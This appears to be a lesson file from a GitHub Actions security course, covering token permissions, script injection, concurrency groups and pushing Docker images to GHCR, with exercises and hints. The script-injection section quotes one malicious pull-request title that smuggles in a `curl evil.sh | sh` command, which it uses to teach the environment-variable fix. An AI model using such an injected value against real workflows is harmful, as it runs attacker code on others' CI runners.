---
id: actions-safe
title: "Safe workflows: permissions, secrets and images"
order: 8
minutes: 18
interviewWeight: 2
topics: [github actions, ci/cd, security, permissions, secrets, concurrency, ghcr, docker build]
---

## concept
A workflow runs code with access to your repository and your secrets, so treat it like production code:

- **least privilege**: every run gets a `GITHUB_TOKEN`; give it only the permissions the job needs;
- **secrets** come from `${{ secrets.NAME }}` (repository, organisation or environment secrets). GitHub masks them in logs, but only exact matches: never print or transform them. Pull requests from **forks** get no secrets at all;
- **untrusted input** (a pull request's title, a branch name, an issue body) is data an attacker controls. Never paste it into a shell script.

## step permissions-injection
title: Least privilege and script injection
kind: code
lang: yaml
check: script
minutes: 7

### concept
**Permissions.** `permissions:` at the top of a workflow sets the `GITHUB_TOKEN`'s rights for every job (a job can set its own). `write-all` lets any step push code, create releases or change issues. Start from `contents: read` and add only what a job needs (`packages: write` to push an image, `pull-requests: write` to comment).

**Script injection.** GitHub replaces `${{ … }}` **before** the shell runs, so the value becomes part of the script. A pull request titled `a"; curl evil.sh | sh; echo "` then runs as code on your runner. The fix: pass the value through an **environment variable** and use the variable in the script:

```yaml
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "$TITLE"
```

Now the shell sees a variable, never code. Do the same with secrets: put `${{ secrets.X }}` in `env:`, and use `$X` in the script, so the secret never becomes part of the script text.

### interview
I set the workflow's permissions to contents: read and grant more per job only when needed, because the GITHUB_TOKEN otherwise may have write access. I never interpolate untrusted event data like a pull request title directly into run scripts, since expressions are substituted before the shell runs and that allows script injection; I pass such values, and secrets, through environment variables instead.

### task
Make this workflow safe:

1. the `GITHUB_TOKEN` gets only **`contents: read`** (no `write-all`);
2. the title check gets the pull request title from an **environment variable** `TITLE`, not from `${{ }}` inside the script;
3. the coverage upload gets the token from an **environment variable** `COVERAGE_TOKEN`, not from `${{ secrets… }}` inside the script.

### hints
1. Replace the permissions value with a map that has one entry. Each of the two steps can have an env map next to its run script.
2. Move each expression into the step's env under the variable's name, and in the script refer to the variable with a dollar sign, inside double quotes.

## step concurrency
title: Concurrency for CI and deploys
kind: code
lang: yaml
check: script
minutes: 5

### concept
Push three commits to a pull request quickly and three CI runs start. Only the last one matters. **`concurrency`** puts runs in a group: only one runs at a time, and with `cancel-in-progress: true` a new run cancels the old one.

```yaml
concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}
```

The group is per workflow and branch, so pull requests don't cancel each other, and only pull request runs are cancelled (every push to main still finishes).

Deploys are different: **never** cancel a deploy halfway. Give the deploy job its own group, such as `production`, with `cancel-in-progress: false`: a new deploy waits until the running one finishes.

### interview
I use concurrency groups keyed on the workflow and the branch, so a new push to a pull request cancels its outdated CI run and saves runner minutes. Deploy jobs get their own group per environment with cancel-in-progress false, so two deploys never run at once and a running deploy is never cut off halfway.

### task
1. Add a **workflow-level** `concurrency` with a group made of `github.workflow` and `github.ref`, which cancels runs in progress (for every run, or only for pull requests);
2. give the **`deploy`** job its own concurrency group **`production`** that does **not** cancel a running deploy.

### hints
1. One concurrency key goes at the top level, next to on and jobs, and another inside the deploy job.
2. Build the top-level group from the two context values in expressions. The deploy group is a plain name, with cancel-in-progress set to false.

## step build-push
title: Build and push an image to GHCR
kind: code
lang: yaml
check: script
minutes: 7

### concept
Docker's official actions build images the modern way:

| Action | Does |
|---|---|
| `docker/setup-buildx-action` | sets up BuildKit (multi-platform builds, cache export) |
| `docker/login-action` | logs in to a registry; for GitHub's registry use `ghcr.io`, `${{ github.actor }}` and `${{ secrets.GITHUB_TOKEN }}`: no personal token needed |
| `docker/metadata-action` | makes tags and labels from the event: the branch, the git SHA, a version tag |
| `docker/build-push-action` | builds and pushes, with `tags`, `labels`, `push` and a cache |

- The job needs **`packages: write`** to push to `ghcr.io`.
- `push: ${{ github.event_name != 'pull_request' }}` builds pull requests (to prove the Dockerfile works) but pushes only real commits.
- `cache-from: type=gha` and `cache-to: type=gha,mode=max` keep the layer cache in GitHub's cache, so CI builds reuse layers like your laptop does.
- Tag with the **commit SHA**: an exact, unchangeable name for what you deploy and roll back to.

### interview
In CI I build images with docker/build-push-action on Buildx, with the layer cache stored in the GitHub Actions cache, and I push to GHCR using the built-in GITHUB_TOKEN with packages write permission, so there's no long-lived registry password. metadata-action tags the image with the commit SHA and the branch, and pull requests build without pushing.

### task
Replace the hand-written `docker` commands in the `image` job with the official actions (each pinned to a version):

1. give the job **`contents: read`** and **`packages: write`**;
2. set up Buildx; log in to **`ghcr.io`** with **`github.actor`** and **`secrets.GITHUB_TOKEN`**;
3. make tags with `docker/metadata-action` (id `meta`, images `ghcr.io/${{ github.repository }}`);
4. build and push with `docker/build-push-action`, pushing **only when the event is not a pull request**, using the tags and labels from `meta`, with the **`gha`** cache in both directions.

### hints
1. The job gets a permissions map with two entries. The steps are checkout, then the four Docker actions in the order of the table.
2. The login needs the registry, a username and a password under with. The build step's push value is an expression that compares the event name; its tags and labels read the outputs of the step with the id meta; the two cache inputs name the gha type, and the second adds mode max.
